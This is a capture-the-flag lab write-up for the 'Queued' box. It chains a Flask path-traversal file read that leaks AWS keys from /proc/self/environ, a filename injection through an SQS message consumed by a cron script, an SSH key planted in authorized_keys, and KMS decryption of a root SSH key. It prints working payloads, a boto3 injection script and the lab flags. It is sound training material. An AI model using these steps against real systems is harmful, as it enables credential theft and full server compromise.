# Queued

**Platform:** [Hack Smarter Labs](https://www.hacksmarter.org/completion/b7fca8ae52a8567d)\
**Category:** Web application → AWS cloud\
**Date:** December 2026

***

This lab is a realistic web-to-cloud pivot. A small company runs a Flask app called Nyan CMS on an EC2 instance. The app leaks a long-lived AWS credential through a file read. That credential can send messages to an SQS queue, which a cron job consumes without sanitising the filename. That cron job gives you SSH as `gregor`. `gregor` has a second AWS credential that can pull an encrypted file from S3 and decrypt it with KMS. The plaintext is the root SSH key.

The whole chain is six links, and it maps directly onto how real breaches happen: each single finding on its own is High severity; the chain is Critical.

***

## The AWS services background

**IAM** - the account's users, roles, and permissions. Every API call is made on behalf of some IAM principal. Users have long-lived access keys; roles have temporary credentials that EC2 instances can assume.

**STS** - the "who am I?" endpoint. `aws sts get-caller-identity` tells you which principal you are. Always run it first when you get new credentials.

**SQS** - a message queue. Applications push messages, workers consume them. Crucially: SQS does not delete a message when it is read. It hides it for a visibility timeout (30 seconds by default), then makes it visible again. If the consumer never explicitly deletes the message, it will be re-read forever.

**S3** - object storage. Buckets contain files. Access is controlled by IAM policies.

**KMS** - encryption as a service. The key material never leaves AWS. Whether you can decrypt a blob is purely a policy question - if you have `kms:Decrypt`, you can decrypt it, full stop.

***

## Recon

```bash
$ export TARGET=<TARGET_IP>
$ nmap -p- --min-rate 1000 $TARGET
```

![nmap top 1000 fast scan](<../.gitbook/assets/nmap top 1000 fast scan.png>)

Two ports: 22 and 8080. Nothing else.

```bash
$ nmap -p 22,8080 -sV -sC $TARGET
```

![Nmap service scan](<../.gitbook/assets/Nmap Service Scan.png>)

Werkzeug 3.0.1 running Flask. Current version, no useful CVEs. SSH is also current. So this box is a logic bug, not a CVE chain. The app is called "Nyan CMS" and it looks like a file manager - the classic source of path traversal.

Two facts worth noting:

1. Only 8080 is exposed for web. No 80, no 443.
2. SSH is open. So the goal is a shell on 22, reached via 8080.

***

## Finding the LFI

Visit `http://<TARGET>:8080`.

![HTTP 8080 webpage](<../.gitbook/assets/HTTP 8080 Webpage.png>)

It is a notepad. The list on the left is saved notes. Click one and you get:

```
http://<TARGET>:8080/editor?file=note1
```

That `?file=` is the attack surface. Test whether it validates paths:

```
http://<TARGET>:8080/editor?file=../../../../etc/passwd
```

![LFI showing /etc/passwd](<../.gitbook/assets/LFI showing passwd file.png>)

Full contents of `/etc/passwd`. The parameter is passed to an `open()` call without any canonicalisation. Any file the `www-data` user can read, we can read.

Two users of interest in the output:

* `ubuntu` - default EC2 user, not useful
* `gregor` - non-default, has a login shell, will be our pivot

![Nyan editor with file read in URL](<../.gitbook/assets/Nyan Editor & File Read in URL.png>)

Before moving on, start a terminal logger so every command from here is captured:

```bash
$ cd ~/queued
$ script -a evidence/terminal-log.txt
```

This is non-negotiable on any engagement. You cannot reconstruct commands from memory three hours later.

***

## Stealing the AWS keys

Linux exposes each process's environment block as `/proc/<pid>/environ`. The running process's own environment is `/proc/self/environ`. If the web app was started with static AWS credentials in its environment, the LFI gets them:

```
http://<TARGET>:8080/editor?file=../../../../proc/self/environ
```

![LFI showing AWS env secrets](<../.gitbook/assets/LFI showing AWS env secrets.png>)

Three lines matter:

```
AWS_ACCESS_KEY_ID=AKIA...
AWS_SECRET_ACCESS_KEY=...
AWS_DEFAULT_REGION=us-east-1
```

That is a long-lived IAM user's access key. By default, these do not expire. They only stop working if someone rotates them or the lab resets.

Save them to a file outside the repo, with restricted permissions:

```bash
$ mkdir -p ~/queued/notes
$ cat > ~/queued/notes/creds-web.txt <<EOF
AWS_ACCESS_KEY_ID=AKIA...
AWS_SECRET_ACCESS_KEY=...
AWS_DEFAULT_REGION=us-east-1
EOF
$ chmod 600 ~/queued/notes/creds-web.txt
```

![AWS secrets saved to local file](<../.gitbook/assets/AWS_Secrets saved to local file.png>)

The reason to save them in a file rather than just copying them into the terminal is that you will use them multiple times across multiple profiles and multiple sessions. Notes lost to scrollback are worse than worthless.

***

## Assuming the web identity

```bash
$ aws configure --profile web
```

Enter the three values. Then verify - every single time, on every new credential:

```bash
$ aws sts get-caller-identity --profile web
{
    "UserId": "AIDA...",
    "Account": "461451174369",
    "Arn": "arn:aws:iam::461451174369:user/web"
}
```

![Configuring AWS web profile and verifying](<../.gitbook/assets/Configuring AWS web profile & verifying.png>)

The ARN tells you three things: the account ID (`461451174369`), the principal type (user, not role), and the name (`web`).

**User** not **role** matters. Users have permanent credentials; roles have temporary credentials. A leaked user key is a persistent foothold until rotated. That is a finding in itself, before you have discovered a single permission.

***

## Discovery, including the tools that failed

The question now is: what can `web` actually do?

### CloudFox

`cloudfox aws --profile web all-checks` is the natural next step. It issues every non-intrusive API call across every service in every region - 1,058 calls in total.

![CloudFox web all-checks output](<../.gitbook/assets/Cloufox web all-checks.png>)

826 of those calls returned `AccessDenied`. That is because `web` is scoped to one service and one resource. Running `all-checks` against a low-privilege credential wastes 10 minutes to find out what a single targeted query would find in two seconds.

**Lesson:** enumerate wide when you have no leads. Enumerate narrow when you do. You already have a lead from the earlier recon - the app sends "reports" somewhere - so wide enumeration is the wrong move here.

### Targeted discovery

Ask only what you need:

```bash
$ aws sqs list-queues --profile web
{
    "QueueUrls": [
        "https://sqs.us-east-1.amazonaws.com/461451174369/reports"
    ]
}
```

One queue. Named `reports`. That is the pivot.

***

## Reading the cron source

We know there is a queue. We do not know what consumes it. Guesswork is expensive here - the message format determines whether injection succeeds, and a wrong guess fails silently.

We have an LFI. Read the source.

The cron script is in `/opt/report.sh`:

```
http://<TARGET>:8080/editor?file=../../../../opt/report.sh
```

![LFI reading report.sh](<../.gitbook/assets/LFI reading report_sh.png>)

```bash
#!/bin/bash
# Expected message body: filename=report.txt, content=malicious activity

report=$(aws sqs receive-message \
    --queue-url 'https://sqs.us-east-1.amazonaws.com/461451174369/reports' \
    --region 'us-east-1' \
    --query 'Messages[0].Body' \
    --output text)

if [[ -n "$report" && "$report" != "None" ]]; then
    filename=$(echo "$report" | cut -d ',' -f 1 | cut -d '=' -f 2)
    content=$(echo "$report" | cut -d ',' -f 2- | cut -d '=' -f 2-)

    echo "$content" > "/home/gregor/reports/$filename"
fi
```

Four things matter and nothing else:

1. **The message format is plain text**, `filename=..., content=...`. The comment at the top spells it out. **Not JSON.** This is the trap that the reference writeups usually bury - they send JSON, it silently fails, and the reader assumes the exploit is broken.
2. **The base directory is `/home/gregor/reports/`.** Path traversal to `.ssh/authorized_keys` is exactly one level: `../.ssh/authorized_keys`.
3. **`$filename` is unvalidated.** No canonicalisation, no path check, no assertion that the resolved path stays inside `reports/`. This is arbitrary file write as `gregor`.
4. **The script never calls `DeleteMessage`.** Messages are read once, never deleted, and cycle through visible/invisible every 30 seconds forever. This is the failure mode that costs the most time on this lab: stale messages from an earlier attempt block newer ones.

***

## SQS injection

Now the exploit is mechanical:

1. Generate a fresh SSH keypair.
2. Send one message with body `filename=../.ssh/authorized_keys, content=<public key>`.
3. Wait for the cron to fire.
4. SSH in.

```bash
$ ssh-keygen -t ed25519 -f ~/.ssh/gregor_key -N ""
```

![Creating SSH keypair for gregor](<../.gitbook/assets/Creating SSH keypair for gregor.png>)

**Alternate route** If you (like me) sent several messages and had messages choke as a result i created this script called message.py that solves this very issue. ( The send is a small boto3 script, not a CLI one-liner. Three reasons: no shell quoting problems with the public key, reusable, and auditable. Here it is:

```python
import boto3

session = boto3.Session(profile_name="web")
sqs = session.client("sqs", region_name="us-east-1")

QUEUE_URL = "https://sqs.us-east-1.amazonaws.com/461451174369/reports"

with open("/home/kali/.ssh/gregor_key.pub") as f:
    PUBLIC_KEY = f.read().strip()

MESSAGE_BODY = f"filename=../.ssh/authorized_keys, content={PUBLIC_KEY}"

response = sqs.send_message(QueueUrl=QUEUE_URL, MessageBody=MESSAGE_BODY)
print("Message sent. MessageId:", response["MessageId"])
```

![send\_message.py](<../.gitbook/assets/send_message python script.png>)

Two details in the script matter more than they look:

* `boto3.Session(profile_name="web")` - the script loads the credential from `~/.aws/credentials`. No keys live in code. That is the correct pattern.
* `MESSAGE_BODY` is an **f-string**, not `json.dumps(...)`. JSON fails silently against `report.sh`'s `cut` parser. Read the source, match the format.

### The trap: purge first

Because `report.sh` never deletes messages, any message sent during an earlier failed attempt is still in the queue. SQS is roughly FIFO - the cron job will re-read the old message first, forever, and never get to the new one.

![Failed injection attempt - wrong message format](<../.gitbook/assets/Send gregor key via AWS SQS- Failed.png>)

That screenshot is my first attempt. It failed because I sent JSON. The message went into the queue and stayed there, blocking every retry until I purged.

Purge first:

```bash
$ aws sqs purge-queue \
    --queue-url "https://sqs.us-east-1.amazonaws.com/461451174369/reports" \
    --profile web

$ aws sqs get-queue-attributes \
    --queue-url "https://sqs.us-east-1.amazonaws.com/461451174369/reports" \
    --attribute-names "ApproximateNumberOfMessages" "ApproximateNumberOfMessagesNotVisible" \
    --profile web
{
    "Attributes": {
        "ApproximateNumberOfMessages": "0",
        "ApproximateNumberOfMessagesNotVisible": "0"
    }
}
```

Both zero. Good. Now send.

```bash
$ python3 evidence/send_message.py
Message sent. MessageId: <uuid>
```

![Script execution](<../.gitbook/assets/scripts execution.png>)

### Verification, done right

Wait 90 seconds. Then check:

```bash
$ aws sqs get-queue-attributes \
    --queue-url "https://sqs.us-east-1.amazonaws.com/461451174369/reports" \
    --attribute-names "ApproximateNumberOfMessages" "ApproximateNumberOfMessagesNotVisible" \
    --profile web
{
    "Attributes": {
        "ApproximateNumberOfMessages": "0",
        "ApproximateNumberOfMessagesNotVisible": "1"
    }
}
```

![Watching the queue](../.gitbook/assets/SQS_status_after_script_30_seconds.png)

`0 / 1` means one message is currently invisible - being processed. The cron job picked it up.

But queue counts are approximate. The **reliable** verification is to use the LFI to read what the cron actually wrote:

```
http://<TARGET>:8080/editor?file=../../../../home/gregor/.ssh/authorized_keys
```

If your public key is there, injection worked. If the file is empty after 3 minutes, the message format is wrong - go back and re-read `report.sh`.

In a real engagement, this is the difference between "we believe the file was written" and "we verified the file was written." Always verify.

***

## SSH as gregor

```bash
$ ssh -i ~/.ssh/gregor_key gregor@<TARGET>
The authenticity of host '...' can't be established.
ED25519 key fingerprint is SHA256:...
Are you sure you want to continue connecting? yes
gregor@ip-XX-XX-XX-XX:~$
```

![Shell as gregor](<../.gitbook/assets/Shell as gregor using private key.png>)

That host-key prompt is expected on every first connection. Type `yes`.

User flag:

```bash
gregor@ip-XX-XX-XX-XX:~$ cat user.txt
6455efc98c9902567ebaccc61dc17124
```

***

## Lateral movement: gregor's AWS creds

`gregor` is an OS user, but he also has AWS credentials on disk. In real engagements, this is where an OS boundary becomes a cloud boundary - they are not the same thing.

```bash
gregor@ip-XX-XX-XX-XX:~$ cat ~/.aws/credentials
[default]
aws_access_key_id = AKIA...
aws_secret_access_key = ...
```

![gregor has AWS secrets](<../.gitbook/assets/Gregors shell has aws secrets.png>)

Back on Kali:

```bash
$ aws configure --profile gregor
$ aws sts get-caller-identity --profile gregor
{
    "Arn": "arn:aws:iam::461451174369:user/gregor"
}
```

![AWS configure profile gregor](<../.gitbook/assets/AWS configure profile gregor.png>)

Different IAM user. Same account. Different permissions.

***

## S3 and KMS

List buckets:

```bash
$ aws s3 ls --profile gregor
2024-09-12 15:43:21 backups-461451174369
```

One bucket. One object inside it:

```bash
$ aws s3 ls s3://backups-461451174369/ --profile gregor
2024-09-12 15:43:22       1560 access.enc
```

Download:

```bash
$ mkdir -p ~/queued/evidence
$ aws s3 cp s3://backups-461451174369/access.enc ~/queued/evidence/access.enc --profile gregor
```

![gregor S3 bucket backup download](<../.gitbook/assets/gregor S3 bucket backup data download.png>)

Inspect the envelope before decrypting:

```bash
$ jq 'keys' evidence/access.enc
["CiphertextBlob", "KeyId"]
$ jq -r '.KeyId' evidence/access.enc
arn:aws:kms:us-east-1:461451174369:key/<KEY_ID>
```

![Access encoded key structure](<../.gitbook/assets/Access endoded key.png>)

That structure - `CiphertextBlob` plus `KeyId` - is the KMS envelope. To decrypt, we need `kms:Decrypt` on that key.

Extract the raw ciphertext and decrypt:

```bash
$ jq -r '.CiphertextBlob' evidence/access.enc | base64 -d > evidence/ciphertext.bin

$ aws kms decrypt \
    --ciphertext-blob fileb://evidence/ciphertext.bin \
    --query Plaintext \
    --output text \
    --profile gregor \
    | base64 -d > evidence/root_key

$ head -1 evidence/root_key
-----BEGIN OPENSSH PRIVATE KEY-----
```

![KMS decryption to get root SSH key](<../.gitbook/assets/AWS KMS decrryption to get SSH private key of root.png>)

Two CLI details worth memorizing:

* `fileb://` (with the **b**) reads a file as binary. For text files, use `file://`. Get it wrong and KMS returns `InvalidCiphertextException`.
* `--query Plaintext --output text` returns the base64-encoded plaintext. Pipe through `base64 -d` to get the actual key bytes.

The KMS key itself was not stolen. The key material never leaves AWS. We just had a principal with permission to call `kms:Decrypt`. That is the lesson: KMS is a **policy** boundary, not a cryptographic one.

***

## Root

```bash
$ chmod 600 evidence/root_key
$ ssh -i evidence/root_key root@<TARGET>
root@ip-XX-XX-XX-XX:~# cat /root/root.txt
f33109e01d99d64775459d1dd41d593e
```

![Root shell and flag](<../.gitbook/assets/Root shell & flag.png>)

Full compromise.

***
